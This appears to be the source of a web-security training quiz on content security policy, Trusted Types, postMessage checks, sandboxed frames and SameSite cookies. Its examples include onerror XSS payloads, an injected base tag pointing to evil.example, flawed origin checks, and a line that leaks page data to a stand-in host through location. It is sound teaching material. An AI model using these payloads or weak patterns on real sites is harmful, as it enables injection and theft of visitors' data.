# Sources : MDN (CSP, strict-dynamic, Trusted Types, postMessage, iframe sandbox, Set-Cookie, Integrity-Policy, COOP, setHTML ;
# consultés le 30 décembre 2026), OWASP Content Security Policy, CSRF et Third Party JavaScript Cheat Sheets, W3C CSP3 et SRI.
# Les pages avec une politique sont exécutées dans Chrome et Firefox (CSPJ), politique posée par la balise meta.
from seclib import *

card('second-net','Second net','A content policy in the browser does not remove the flaw from your page: it prevents, in many cases, the injected script from running. An old browser, a mistake in the policy, an attack without a script, and the flaw is there again. Correct the page, add the policy as well, and never let one replace the other.','The policy blocked the attack: good. Now repair the comment field.','A browser protection which limits the effects of a flaw without repairing it.')
card('mark-rather-than-list','Mark rather than list','A policy that allows whole domains is long and often bypassed: a large public domain also hosts files that help the attacker. The current advice is to mark your own scripts, by a random number for each answer or by a fingerprint, and to trust only the marks.','A number for each answer, instead of 34 domains allowed.','Authorizing scripts one by one by a sign, instead of trusting whole sites.')
card('trust-that-is-passed-on','Trust that is passed on','With strict-dynamic, a script that carries the right mark may load others, without listing them. This makes strict policies livable with tools that load their own pieces. The other side: if this marked script lets a stranger choose what it loads, the trust goes with it.','Your marked loader adds the map script by itself.','An approved program may bring in others, for better and for worse.')
card('number-served-twice','Number served twice','The random number of the policy is worth something only if nobody can predict it. If a cache keeps the page, everyone receives the same one, and an attacker can read it, then use it. Make a new one for each answer, or prefer fingerprints for pages that are stored.','The same number in the page at 9:00 and at 17:00: cache.','A random mark that has become predictable, because the page was stored.')
card('forgotten-lines','Forgotten lines','A policy on scripts leaves other doors. An injected base tag changes the address of all your relative files; a form can send what is typed elsewhere; an old plugin object can be placed. Add base-uri, form-action and object-src. default-src does not replace the first two.','base-uri \'none\'; object-src \'none\'; form-action \'self\'','Rules of the policy that have to be written because the general rule does not cover them.')
card('try-the-stricter-one','Try the stricter one','A browser accepts two policies at once: one that blocks, and one that only reports. Keep the present one active, and test the next one beside it. You see what it would break, without breaking it. Then you replace, and start again a notch higher.','Active: tolerant. Under observation: without inline code.','Observing a stronger policy in silence beside the one in force.')
card('reports-to-be-sorted','Reports to be sorted','Most reports of violations do not come from attacks: browser extensions, translation tools, an old page forgotten. Group them by directive and by blocked address, set aside what your site never loads, and look at what appears suddenly on many visitors. A report is a clue, neither a proof nor a protection.','9,000 reports from one extension, 40 from your payment page.','Separating the noise of visitors\' tools from what really concerns your pages.')
card('ways-out-remain','Ways out remain','Limiting the addresses that a page can contact slows down theft of data, but does not stop it all: a simple change of page, with the data in the address, is not covered by the rules on connections. If a hostile script runs, consider that it can speak. The real work is to prevent it from running.','connect-src \'self\', and yet: location = "https://x/?" + data','Data can still leave the page by another path than the one that is closed.')
card('box-without-a-key','Box without a key','A frame with sandbox is a box: without scripts, without forms, without access to the site around it. You then give back what is needed, one right at a time. If the content comes from your own origin, giving both scripts and same-origin lets it remove its own box.','Preview of a message: sandbox with nothing given back.','Isolating a piece of content in a frame, and giving back rights sparingly.')
card('another-domain-for-files','Another domain for files','A page written by a user and served from your address runs with the rights of your site. Serve these files from a distinct domain, without any useful cookie. Large services do so for this reason. A subdomain is not always enough: cookies can be shared between brothers.','Site: example.com. Files of users: example-files.net.','Keeping what users send away from the address where people are logged in.')
card('who-is-speaking','Who is speaking?','Any window that has a reference to yours can send it a message. Before reading it, compare the origin with the exact address expected, whole, by strict equality. "Begins with" or "contains" let through a similar name. Then check the content as if it came from a form.','e.origin === "https://pay.example", and nothing else.','Checking the sender of a message between windows before using it.')
card('to-whom-do-you-speak','To whom do you speak?','When sending a message to another window, give the exact address of the recipient. With a star, the message goes to whoever occupies the window at that moment, even if it has gone to another site in the meantime. Never a star for a token, an identity, or an amount.','postMessage(token, "https://app.example")','Naming the recipient of a message between windows, instead of sending it to all.')
card('cut-from-the-opener','Cut from the opener','A window that opens yours may keep a link with it: move it, count its frames, guess things. The header Cross-Origin-Opener-Policy: same-origin cuts this link with other sites. Try it first on pages with sensitive data: payments and logins by pop-up window may need this link.','Opened from elsewhere, your page has no opener any more.','Separating your page from the windows of other sites that open it.')
card('frozen-file','Frozen file','With the integrity attribute, the browser compares the fingerprint of the file with the one you wrote, and refuses it if a single character differs. Perfect for a numbered version, unusable for a file that its author changes without warning. It says that the file has not changed, not that it is healthy.','lib-3.2.1.js changed by one letter: not executed.','Refusing an external file whose content is not exactly the one approved.')
card('publishing-without-review','Publishing without review','A tag manager lets people add scripts to your site from a web page, without a developer. Its account is then worth as much as access to the code: second factor, few people, approval by two, history read. And keep it off the pages where people pay or type a password.','A trainee adds a "survey" script on all the pages.','A tool which adds code to the site outside the usual checks.')
card('bare-payment-page','Bare payment page','The page where people pay or log in deserves almost nothing: your code, the payment, and that is all. No chat, no measuring of audience, no advertising. Each outside script there can read what is typed. It is easier to defend three scripts than thirty, and to notice a fourth.','Home page: 14 scripts. Payment page: 2.','Reducing outside code to the minimum where sensitive data is typed.')
card('brothers-of-the-same-site','Brothers of the same site','For cookies, blog.example.com and shop.example.com are the same site, though two origins. A SameSite cookie therefore goes along with a request from one to the other. A forgotten blog, hacked, then becomes a good starting point. Watch the small subdomains, and check the exact origin.','Request from blog. to shop.: the Lax cookie is sent.','Subdomains that the browser treats as one family when it sends cookies.')
card('links-still-carry','Links still carry','SameSite=Lax holds the cookie back on a form sent from elsewhere, but lets it go with a link that is followed. If a simple address deletes or buys something, a link is enough to trigger it. So: actions that change something by POST, with a check of the origin or a token.','<a href="https://shop.example/delete?id=7">','The cookie does travel when somebody follows an ordinary link from another site.')
card('gate-that-lets-all-in','Gate that lets all in','Trusted Types forces every text turned into HTML to pass through a gate written by you. If this gate returns the text as it is, the errors disappear and so does the protection. Keep few gates, short, named, which really clean, and treat any new one as sensitive code.','createHTML: s => s   // green, and useless','A checking function required by the browser, but which checks nothing.')
card('header-lost-on-the-way','Header lost on the way','The header is in the code, but does it arrive? A cache, an error page, a subdomain or a file server may answer without it. Look at the real answers, from outside, on several pages: home, error 404, login, documents. Then put this check in the automatic tests.','/login: present. /old-page (404): absent.','Checking that the protection is really in what the visitor receives.')

P='''
<meta http-equiv=
 "Content-Security-Policy"
 content="script-src 'nonce-a1'">
'''
q(CSPJ('The policy asks for the mark a1. What does this page print?',P+'''<script nonce="a1">
  console.log("A")
</script>
<script>
  console.log("B")
</script>
''',['A','A, B','B','Nothing at all'],'The second script does not carry the mark: it is refused. This is what would happen to a script injected in a comment, provided that the attacker cannot know the mark.'),
  CSPJ('A comment contains an image with an onerror. What does this page print?',P+'''<img src="x"
  onerror="console.log('attack')">
<script nonce="a1">
  setTimeout(() =>
    console.log("page"), 100)
</script>
''',['page','attack, page','attack','Nothing at all'],'Code written in an attribute cannot carry the mark, so it is refused. The flaw is still there: the comment should have been escaped before being displayed.'))
q(Q('The policy has blocked an attack through the comments. What remains to be done?',['Correct the display of the comments','Nothing: the attack was unsuccessful','Allow the script, to see what it does','Remove the policy, now that it served'],'The injected text is still on the page. It could display a false form, or run in a browser without support. The net has worked: now repair the hole.'),
  Q('The team proposes: "Let us put a policy, that will avoid rereading the 200 displays of text." What do you answer?',['It limits the damage, it does not correct','Good idea: it replaces escaping entirely','Useless: a policy has no effect on scripts','Good idea, if it is longer than 200 lines'],'It is a second protection. Forms, links and texts injected without a script pass through. Both are needed, starting with the display.'))
q(TX('Two policies. Which one is the hardest to bypass, if the marks are new for each answer?','''
A  script-src 'self'
     https://cdn.example
     https://*.bigcloud.example
B  script-src 'nonce-(random)'
     'strict-dynamic'
''',['B: only marked scripts can start','A: it names the authorized places','Both, as they both cover scripts','A: three sources rather than none'],'Anyone may be able to put a file on the large cloud, which A accepts. B does not look at where the script comes from, but at whether you marked it.'),
  Q('Why is a long list of allowed domains fragile?',['One of them may host a file useful to attackers','The browser only reads the first ten of the list','Domains must be renewed and paid for each year','The visitors can add their own domains to the list'],'A public CDN contains thousands of libraries, some of which help to run code. The longer the list, the more likely it is that one entry is enough.'))
q(CSPJ('The first script loads a second one. What does this page print?','''
<meta http-equiv=
 "Content-Security-Policy"
 content="script-src 'nonce-a1'
 'strict-dynamic'">
<script nonce="a1">
  const s =
    document.createElement("script")
  s.src = "data:text/javascript,"
    + "console.log('child')"
  document.head.append(s)
</script>
''',['child','Nothing at all','An error on the mark','a1'],'The marked script passes its trust on to the one it creates. Handy for a loader. But if the address came from the URL of the page, a stranger would choose the child.'),
  Q('A policy uses strict-dynamic. A marked script loads the address found in the parameter ?plugin=. What is the result?',['An attacker chooses the script by a link','The browser refuses any external address','The mark is asked for again at each load','The parameter is cleaned by the browser'],'The trust follows the marked script, whatever it does. Only load addresses from a fixed list, written in your code.'))
q(TX('The page is requested twice. What is wrong?','''
9:00   nonce-k3Vq  X-Cache: MISS
17:00  nonce-k3Vq  X-Cache: HIT
''',['The mark can be read, then reused','The mark is far too short for a page','The page has changed since 9 o\'clock','The policy is missing at 17 o\'clock'],'The cache serves the same mark to everybody. An attacker opens the page, reads k3Vq, and puts it in the injected script. Leave these pages out of the cache, or use fingerprints.'),
  Q('The pages of your site are all prepared in advance, then served by a CDN, without any server that writes them on request. Which mark suits the inline scripts?',['A fingerprint of each script, computed in advance','A random number, chosen when the site is prepared','A random number, chosen by the browser each time','The word unsafe-inline, provided for such cases'],'The fingerprint depends on the content of the script: it can be public without helping anyone. A number fixed in advance would be the same for all, thus readable.'))
q(J('An attacker manages to inject the first line. From which address will app.js be loaded?','''
<base href="https://evil.example/">
<p></p>
<script>
  const a = document
    .createElement("a")
  a.href = "app.js"
  console.log(a.host)
</script>
''',['evil.example','The one of your own site','app.js','Nothing: base is refused'],'One line without a script, and all your relative addresses change house. base-uri \'none\' in the policy refuses it, if your site does not use base.'),
  Q('Your policy contains only: default-src \'self\'. Which door does it leave open?',['A false form sent to another site','An image loaded from another site','A script loaded from another site','A font loaded from another site'],'form-action is not covered by default-src, nor is base-uri. The three others are loads, which default-src governs in the absence of a more precise rule.'))
q(CSPJ('Two policies on the same page. What does it print?','''
<meta http-equiv=
 "Content-Security-Policy"
 content="script-src
 'unsafe-inline'">
<meta http-equiv=
 "Content-Security-Policy"
 content="script-src 'nonce-a1'">
<script>console.log("A")</script>
<script nonce="a1">
  console.log("B")
</script>
''',['B','A, B','A','Nothing at all'],'Each policy must agree. Adding one can only tighten. A tolerant policy added by a plugin therefore does not cancel yours, but yours can break the plugin.'),
  Q('You want to go from a tolerant policy to a strict one, without a breakdown. What do you do?',['Keep the first, observe the second','Remove the first, wait, add the other','Put the strict one, on a Friday evening','Put both of them in blocking mode at once'],'The header Report-Only accompanies the active one: it reports what the strict one would block. When the reports are clean for real pages, you switch over.'))
q(TX('Reports received in one day. Which line do you look at first?','''
count  blocked address     page
9,100  extension://        all
  640  translate tool      all
   38  https://x-cdn.top   /payment
''',['x-cdn.top: unknown, on the payment page','extension: it is the biggest of the three','translate: it affects every page of the site','None: the policy has done its work already'],'You never load this address. 38 visitors on the payment page: a script has been added, perhaps by a supplier. The first two come from the tools of the visitors.'),
  Q('No violation report has been received for a month. What do you conclude?',['First check that a test violation arrives','The site is free from any injection flaw','The policy is perfect and can stay as is','The attackers have all given up for good'],'The address of the reports may be wrong, or the header lost. Trigger a violation yourself. Silence is worth something only if we would have heard the noise.'))
q(Q('A hostile script runs in the page. The policy says connect-src \'self\'. Can data leave?',['Yes, for example by changing the page','No: every contact outside is blocked','No, except during the first few seconds','Yes, but only towards your own server'],'connect-src governs fetch and its cousins. A change of page, with the data in the address, is not one of them. Once the script runs, consider that the data on the page is lost.'),
  Q('What is the best use of connect-src?',['To slow a leak down, in addition to the rest','To replace the check of the text displayed','To prevent hostile scripts from being executed','To allow other sites to read your answers'],'It closes the simplest paths, and reveals unexpected calls in the reports. The execution of scripts is governed by script-src.'))
q(J('The framed page sends a message to yours. What do you receive?','''
<script>
  onmessage = e =>
    console.log(e.origin)
</script>
<iframe sandbox="allow-scripts"
 srcdoc="<script>
  parent.postMessage('hi', '*')
 </script>"></iframe>
''',['null','The address of your site','hi','Nothing at all'],'Without allow-same-origin, the framed page has a separate origin, displayed as null. It cannot read your cookies or your page. Several isolated frames all say null: identify the frame, with e.source.',wait=400),
  Q('A preview of a page written by users is shown in a frame from your own origin, with sandbox="allow-scripts allow-same-origin". What is the problem?',['Its scripts can remove the box themselves','Its scripts are blocked, so nothing appears','The preview can no longer load its images','The box is too strong for a simple preview'],'With the same origin and scripts, it reaches the page around it and withdraws the attribute. Give one or the other, or better, serve this content from another domain.'))
q(Q('Users can publish HTML pages. Where do you serve them from?',['A separate domain, without your cookies','The main domain, in a folder named /users','The main domain, but only to those logged in','The admin domain, as it is better guarded'],'Under your address, their scripts would act with the session of the visitor. On another domain, they have nothing to steal. Add a reporting button: these pages can still deceive.'),
  Q('Why can a subdomain such as files.example.com be insufficient for files from users?',['It can set cookies for the whole example.com','It always shares the storage of example.com','It is loaded more slowly than another domain','It cannot be protected by an HTTPS certificate'],'A page there can set a cookie valid for all the brothers, and requests to them count as "same site". The local storage, on the other hand, is separate for each origin.'))
q(J('This check wants to accept only the shop. What does it print?','''
const good = o =>
  o.startsWith("https://shop.example")
console.log(good(
  "https://shop.example.evil.test"))
''',['true','false','undefined','An error'],'The address begins well and ends elsewhere. Compare the whole origin, with ===. The same trap exists with includes, or with a pattern without an end.'),
  J('This check wants to accept example.com and its subdomains. What does it print?','''
const good = o =>
  new URL(o).hostname
    .endsWith("example.com")
console.log(
  good("https://notexample.com"),
  good("https://a.example.com"))
''',['true true','false true','true false','false false'],'The dot is missing: notexample.com belongs to somebody else. Compare with "example.com" exactly, or with ".example.com" if you really trust every subdomain.'))
q(Q('A login window sends the session token to the page that opened it, by postMessage(token, "*"). Who can receive it?',['Whoever holds that window at that moment','Only the page from the same site as it','Only the page that had asked for the token','Nobody, as the star cancels the message'],'If the opener has gone to another site, or was hostile from the start, it receives the token. Give the exact address: the browser then delivers only to it.'),
  Q('You send an amount to a payment frame. Which second argument do you choose?',['"https://pay.example"','"*"','"https://*.example"','"/"'],'The exact origin of the recipient. If the frame has been replaced by another site, the message is not delivered. "/" designates your own origin, not that of the payment.'))
q(Q('What does Cross-Origin-Opener-Policy: same-origin do, when another site opens your page in a new window?',['It cuts the link between the two windows','It prevents your page from being displayed','It lets the other site read your cookies','It asks the visitor for an authorization'],'The other site cannot steer or observe your window any more. Your page is displayed normally. It says nothing about frames, which frame-ancestors governs.'),
  Q('After adding this header (same-origin) on the login page, "Continue with X" in a pop-up window no longer works. Why?',['The two windows no longer have a link','The X service has refused your password','The pop-up has been closed by the visitor','The header has deleted the login cookies'],'The pop-up can no longer send its answer to the page. Use a redirect, or same-origin-allow-popups if this path is indispensable. Hence the interest of trying before.'))
q(Q('A script comes from a supplier, with an integrity attribute. The supplier publishes a correction under the same address. What happens?',['The browser refuses the new file','The browser takes the new file at once','The browser asks you which one to use','The browser corrects the fingerprint'],'One changed character is enough. This is the aim, but the function stops for all your visitors. Ask for addresses with a version number, which do not change.'),
  Q('What does a correct fingerprint on an outside script guarantee?',['The file is the one you had approved','The file does not contain any flaw at all','The supplier has never been hacked before','The file will be corrected automatically'],'If the file was already trapped on the day you computed it, you froze the trap. Read or compare first, freeze afterwards.'))
q(Q('A tag manager is installed on every page. The password of a colleague who may publish in it is stolen, and no second factor is asked. What can the thief do?',['Add a script to all your pages at once','Read the audience figures, and no more','Change the colors of the tags in the tool','Nothing, without a developer to approve'],'By default, this account publishes code. Second factor, few people with the right to publish, approval by two, and no manager on the payment page.'),
  Q('Which rule keeps a tag manager useful, with less danger?',['A second person approves each publication','Each colleague has the same shared account','The scripts are only added in the evening','The names of the tags are written in English'],'Two people see the change before the visitors do. A shared account would remove any trace of the author.'))
q(Q('Which script has a good reason to be on the page where people type their card?',['The one of the payment service itself','The one that measures the audience','The one that displays the live chat','The one that shows advertising'],'The three others would work as well on the page before or after. On this page, they could read what is typed there. Remember the frame of the payment service, which isolates the card from your own page.'),
  Q('Your payment page has 14 outside scripts. Where do you begin?',['Remove those the payment does not need','Compute a fingerprint for all the fourteen','Move them all to the bottom of the page','Load them all from a single supplier'],'What is no longer there no longer has to be watched. Then isolate, freeze and monitor the few that remain.'))
q(Q('blog.example.com is hacked. One of its pages sends a form by POST to shop.example.com, both in HTTPS. The session cookie of the shop is SameSite=Lax. Is it sent?',['Yes: both of them are the same site','No: they are two different origins','No: Lax blocks every POST request','Yes, but only with a plain HTTP link'],'"Site" is wider than "origin". Lax stops the POST requests of other sites, not those of a brother. Compare the exact origin on the server, or use a token.'),
  Q('Which value of the Sec-Fetch-Site header describes a request from blog.example.com to shop.example.com, both in HTTPS?',['same-site','same-origin','cross-site','none'],'The browser itself writes this header, a page cannot change it. For an action that changes something, accepting only same-origin also puts aside the brothers. "none" means that the person typed the address, for example.'))
q(Q('The session cookie is SameSite=Lax. Another site displays a link to https://shop.example/delete?id=7, and Ana clicks. What does the shop receive?',['The request, with the cookie of Ana','The request, but without any cookie','Nothing: the link is blocked by Lax','A request for permission to delete'],'Lax lets the cookie go with a link that opens the page. Without that, one would be logged out after each link. It is the address that should not delete anything.'),
  Q('How do you protect the deletion of an order?',['POST, with a check of the request origin','GET, with a very long and complex address','GET, with a message "are you sure?" before','A link in red, placed at the bottom of page'],'Changing something by POST puts it out of reach of a simple link. The check of the origin, or a token, handles the rest. A message in the page does not protect the address itself.'))
TT='''
<meta http-equiv=
 "Content-Security-Policy" content=
 "require-trusted-types-for 'script'">
<p id="p"></p>
<script>
'''
q(CSPJ('The browser supports Trusted Types. What does this page print?',TT+'''  try {
    p.innerHTML = "<b>hi</b>"
    console.log("written")
  } catch (e) {
    console.log(e.name)
  }
</script>
''',['TypeError','written','hi','SyntaxError'],'An ordinary text no longer enters innerHTML: it must pass through a gate declared by you. Every forgotten place shows itself, instead of waiting for an attacker.'),
  CSPJ('The browser supports Trusted Types. Somebody adds this so that the errors disappear. What does the page print?',TT+'''  trustedTypes.createPolicy(
    "default", {
      createHTML: s => s })
  p.innerHTML =
    "<img src=x onerror='" +
    "console.log(1)'>"
</script>
''',['1','TypeError','Nothing at all','undefined'],'The gate returns the text without cleaning it. No more errors, no more protection: the injected code runs. Clean it here with a recognized library.'))
q(J('The page displays a name received from a stranger. What does it print?','''
<p id="p"></p>
<script>
  const name = "<img src=x " +
    "onerror='console.log(1)'>"
  p.textContent = name
  setTimeout(() => console.log(
    p.children.length), 30)
</script>
''',['0','1','1, 1','undefined'],'With textContent, everything remains text: no image is created, so nothing runs. It is the real correction, which works even without a policy.',wait=200),
  Q('At the end of 2026, the setHTML method cleans HTML before displaying it, but some widely used browsers do not have it. How do you use it?',['If it exists; otherwise a cleaning library','Everywhere: the browsers will follow one day','Nowhere: a recent function is never reliable','If it exists; otherwise innerHTML as it is'],'Test its presence, and plan a path that is just as safe for the others. Falling back on innerHTML alone would leave the visitors of these browsers without protection.'))
q(TX('The header is in the configuration. Here are the real answers. What do you do?','''
/              CSP present
/login         CSP present
/missing (404) CSP absent
/files/a.html  CSP absent
''',['Add it on errors and on the files','Nothing: the main pages are covered','Remove it, since it does not work','Hide the pages which do not have it'],'An error page that repeats the address requested, or an HTML file, can also contain an injection. They have the same origin as your site, thus the same cookies.'),
  Q('How do you make sure that the protection headers stay in place?',['A test that reads the real answers, often','A line that recalls them in the guide','A look at the configuration, once a year','A question to the hosting company'],'The configuration says what we want, the answer says what is. A change of CDN may remove a header without any error being displayed.'))

case('The comment that speaks',
 JC('A site displays comments. A visitor writes one that contains an image with an onerror. The page:','''
<div id="c"></div>
<script>
  const text = "Nice! <img src=x" +
    " onerror='console.log(7)'>"
  c.innerHTML = text
</script>
''',[
  S('What does the page print in the console?',['7','Nice!','Nothing at all','An error'],'The text becomes HTML, the image fails, its code runs. At each visitor who reads this page.'),
  S('Comments are plain text. Which correction do you choose?',['Use textContent in place of innerHTML','Refuse the comments that contain "img"','Add a policy, and leave the page alone','Limit the comments to fifty characters'],'Nothing to interpret, so nothing to inject. A list of forbidden words will miss a spelling, and the policy is only the second net.'),
  S('The attack dates from two weeks ago. What do you look for?',['What the script did, and for which visitors','The browser used by the author of the comment','The number of comments received per each day','A nicer way of displaying all the comments'],'Read the code of the comment: does it act for the visitor, send data? Then the sessions and accounts concerned. Correcting the page does not repair the last two weeks.')],
 'Correct the display, then look at what already happened.'),
 JC('Another site must keep bold and links in comments. The page after the correction:','''
<div id="c"></div>
<script>
  const clean = s => s.replace(
    "<script", "")
  const text = "<b>Hi</b><img " +
    "src=x onerror='console.log(7)'>"
  c.innerHTML = clean(text)
</script>
''',[
  S('What does the page print in the console?',['7','Hi','Nothing at all','An error'],'The filter looks for one word, and the attack does not use it. There are dozens of ways of launching code in HTML.'),
  S('What do you use in its place?',['A recognized library, with allowed tags','A longer list of all the forbidden tags','The same filter, applied three times over','A filter that also removes the capitals'],'We list what is permitted, bold and links, and all the rest falls. The library follows the oddities of browsers, which nobody reproduces alone.'),
  S('Links are allowed. What remains to be checked in them?',['That the address starts with https or http','That the text of the link is short enough','That the link opens within the same window','That the site mentioned is known to you'],'An address "javascript:" runs code when clicked. A good library removes it by default: check that your setting does not allow it again.')],
 'Say what is permitted, not what is forbidden.'))
js('commentaire A',X[-1]['code']['src'],'7',wait=250);js('commentaire B',X[-1]['variants'][0]['code']['src'],'7',wait=250)

case('The policy that broke the shop',
 TC('A strict policy is activated for everybody at 10:00. The figures:','''
           orders/h   violations/h
9:00            84              -
10:00           31         12,400
11:00           29         12,100
main block: pay-widget.example
''',[
  S('What do you do at 11:05?',['Go back to observation, orders return','Wait: visitors will get used to it soon','Allow every domain, to be on the safe side','Remove the payment module from the shop'],'The policy blocks the payment module. In observation mode, it goes on reporting without blocking. It is quick, and nothing is lost for later.'),
  S('What had been forgotten before 10:00?',['Observing it on the real payment page','Informing visitors about the new policy','Choosing an hour with many more orders','Writing the policy on one single line'],'A few days of observation would have shown this module, thousands of times. The home page alone does not tell everything.'),
  S('How do you start again?',['Mark the payment script, then observe','Add unsafe-inline, then block again','Copy the policy of another large shop','Give up on policies for this kind of site'],'Correct what the reports show, observe again, then activate for a small share of the visitors. unsafe-inline would remove most of the benefit.')],
 'Observe, correct, then block: in this order.'),
 TC('Another shop has been observing a strict policy for three weeks. The reports of the last seven days:','''
visits                  210,000
reports                   3,900
 browser extensions       3,870
 old page /promo-2023        30
payment, login, cart          0
test violation         received
''',[
  S('Can the policy be activated?',['Yes, after deciding about /promo-2023','No: 3,900 reports are far too many','No: we must reach zero reports first','Yes, but by removing the reports first'],'The extensions of visitors will be there for ever. Zero does not exist. What counts is that your own important pages are silent.'),
  S('Why does the line "test violation" matter?',['It proves that silence is a real silence','It proves that the site has been attacked','It increases the number of reports received','It replaces the observation of the visitors'],'Without it, "0 on payment" could mean that the reports of this page do not arrive.'),
  S('What do you do about /promo-2023?',['Remove it, or repair it, before activating','Allow its old scripts on the whole of site','Leave the entire site in observation mode','Send the visitors a warning about the page'],'An old page is not a reason for weakening all the others. If it serves no purpose any more, removing it also reduces what has to be maintained.')],
 'Aim for silence on your pages, not for zero.'))

case('The message from another window',
 JC('A shop receives the result of the payment by a message between windows. The code:','''
let paid = false
function receive(e) {
  if (e.data.status === "ok")
    paid = true
}
receive({
  origin: "https://evil.example",
  data: { status: "ok" } })
console.log(paid)
''',[
  S('What does this code print?',['true','false','ok','undefined'],'Nobody looks at the sender. Any window that has a reference to the shop can announce that the order is paid.'),
  S('What do you add in the first line?',['Compare e.origin with the exact address','Check that e.data contains the word paid','Check that e.origin contains "pay"','Wait one second before reading e.data'],'A strict equality with the address of the payment. "Contains" would let pay.evil.example through.'),
  S('With this check, can the order be sent?',['No: the server must ask the payment service','Yes: the message now comes from a safe place','Yes, if the customer also confirms the amount','No: messages between windows never arrive'],'The customer controls their own browser and can call receive themselves. The message is used for display. The proof goes from server to server.')],
 'Check who speaks, and never let the browser decide on a payment.'),
 JC('A help widget, in a frame, receives the identity of the customer. The code of the page:','''
const sent = []
const frame = { postMessage:
  (data, to) => sent.push(to) }
const me = { name: "Ana",
  token: "s3cret" }
frame.postMessage(me, "*")
console.log(sent[0])
''',[
  S('To whom is this message addressed?',['To whoever occupies the frame','To the help widget only','To the server of the shop','To nobody: * is refused'],'If the frame has changed address, by a link or a hacked supplier, the new occupant receives the token.'),
  S('Which two corrections do you make?',['Exact recipient, and no token at all','Exact recipient, and a longer token','A star, but only after a few seconds','A star, with the name written in code'],'The widget displays "Hello Ana": the first name is enough. What is not sent cannot be stolen from the supplier.'),
  S('The widget really needs to know who is asking. What do you give it?',['A ticket made for it, short and limited','The session token, as the frame is safe','The password, but only the first letters','The email, in the address of the frame'],'A ticket that is valid only for the help service, for a few minutes. If it leaks, the account of the shop remains closed.')],
 'Name the recipient, and send as little as possible.'))
js('message A',X[-1]['code']['src'],'true');js('message B',X[-1]['variants'][0]['code']['src'],'*')

case('A script we do not remember',
 TC('During a check, you find this on the payment page of a shop:','''
scripts          loaded since
shop.js          always
pay.example/v3   always
stat.example     2023, "to test"
tag-manager      2024
 > survey.js     Tuesday, 18:42
''',[
  S('Which line worries you the most?',['survey.js: recent, and nobody announced it','stat.example: it dates from the year 2023','pay.example: it touches the bank details','shop.js: it is the biggest of these files'],'An addition on Tuesday evening, through a tool which publishes without a developer, on the most sensitive page. Perhaps a colleague, perhaps not.'),
  S('What do you do in the first quarter of an hour?',['Withdraw it, keep a copy, find who added it','Write to all the customers of this Tuesday','Wait for the answer of the marketing service','Delete it with its history, for cleanliness'],'Withdrawing costs little: a survey can wait. The copy and the history will be used to understand. Warning customers comes when you know what it does.'),
  S('It is a harmless survey, added by a colleague. What do you change?',['Payment page: only shop.js and the payment','The colleague loses all access to the site','Nothing, since the script was not harmful','The survey is moved to the top of the page'],'The same path would have served an attacker. The page keeps two scripts, and the manager is no longer loaded there. The survey goes on the page after.')],
 'This time it was a survey. The path remains the same.'),
 TC('A supplier of a review module announces: "Our file was modified by a stranger from 2:00 to 5:00 this morning." Your site:','''
home page
  reviews.example/latest.js
product pages
  reviews.example/2.4.1.js
  with integrity
payment page
  not loaded
''',[
  S('Which visitors may have been affected?',['Those of the home page, from 2:00 onwards','Those of the product pages, all night long','Those of the payment page, as it is always','All of them, since it is the same supplier'],'latest.js is without a fingerprint: the altered file was executed. It stopped at 5:00 at the supplier, but a cache may have kept it for longer: check its duration. On the product pages, a different file would have been refused.'),
  S('What can the altered file have done on the home page?',['Act in the site for logged-in visitors','Read the cards typed on the payment page','Nothing: no form is on the home page','Change the files kept on your server'],'It ran with the rights of your site: it could call it with the session of the visitor. Read the altered file to know, rather than suppose.'),
  S('What do you change on the home page?',['A numbered version, with its fingerprint','The same address, loaded a little later','A second module, in case the first fails','A message that thanks the review supplier'],'The address "latest" means: whatever they want, whenever they want. A frozen version asks for a little work at each update, and this is the price of control.')],
 'Where the file was frozen, the night went by without any effect.'))

case('Which door did it use?',
 TC('Orders were cancelled without the customers asking. The session cookie is SameSite=Lax. Extract from the logs:','''
GET /orders/cancel?id=81
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Cookie: (session of the customer)
''',[
  S('What happened?',['A link on another site cancels the order','A thief has stolen the session cookies','A robot has guessed the order numbers','The customer cancelled, and forgot it'],'The request comes from another site and opens a page, with the cookie of the customer. A link or an automatic change of page is enough.'),
  S('Why did Lax not block it?',['It lets cookies go with followed links','It only protects the cookies of images','It has expired since the last connection','It is only valid on the mobile telephones'],'It is its normal role. It blocks a form sent by POST from another site, not a page opened by GET.'),
  S('What do you correct first?',['Cancelling by POST, with a check of origin','A stricter policy on the scripts of the page','A longer number for each one of the orders','A shorter life for all the session cookies'],'An address that is read must change nothing. Then refuse the actions whose Sec-Fetch-Site is cross-site, with a check of Origin when this header is missing.')],
 'The cookie did what was expected of it. The address did not.'),
 TC('Another shop. Delivery addresses are changed without the customers. The logs:','''
POST /account/address
Sec-Fetch-Site: same-site
Origin: https://old-blog.shop.example
Cookie: (session of the customer)
''',[
  S('Where does the request come from?',['From a brother: the old blog of the shop','From another company, by a false form','From the customer, on their account page','From the server of the shop, by mistake'],'Same family, another origin. The account page would say same-origin.'),
  S('The cookie is SameSite=Strict. Does that change something?',['No: a brother counts as the same site','Yes: Strict would have blocked this POST','Yes: Strict only accepts GET requests','No: Strict is reserved for the banks'],'Strict and Lax reason by site. For them, the blog and the shop are at home. Only a comparison of the exact origin separates them.'),
  S('What do you do about the old blog?',['Close it, and accept only the exact origin','Update its theme, then leave it as it was','Move it to a folder of the shop, /old-blog','Forbid its visitors to buy from the shop'],'Nobody maintains it, and it gives access to the family. Moved into a folder of the shop, it would be worse: the same origin. Then look at who changed what since it was hacked.')],
 'The small forgotten brother has the same surname as you.'))

case('Harmless in its box?',
 TC('A school site displays exercises written in HTML by pupils. Two proposals:','''
A  frame from the same origin
   sandbox="allow-scripts
            allow-same-origin"
B  frame from pupils-files.example
   sandbox="allow-scripts"
''',[
  S('What can a hostile exercise do with proposal A?',['Leave its box, and act as the pupil','Only draw things inside its own frame','Nothing: its scripts are all blocked','Read the files on the disk of the school'],'Same origin and scripts: it reaches the page around it, removes the sandbox, and uses the session of whoever is watching, perhaps a teacher.'),
  S('And with proposal B?',['Deceive inside its frame, without the session','The same things as with proposal A exactly','Read the cookies of the school, not write them','Close the browser of the pupils who watch it'],'Another domain and a separate origin: no cookie, no access to the page. It can still display a false login form: indicate clearly that this content is written by a pupil.'),
  S('An exercise must save a score. What do you allow?',['A message to the page, which checks it','allow-same-origin, to reach the storage','The session token, given to the exercise','A removal of sandbox for this exercise'],'The exercise says "score 14". The page checks which frame is speaking, that it is a number from 0 to 20, and saves it itself.')],
 'Give a small counter to speak through, not the key of the house.'),
 TC('A messaging service displays received emails, with their formatting. The setting:','''
frame     sandbox="allow-popups"
images    loaded from their site
links     open in a new window
''',[
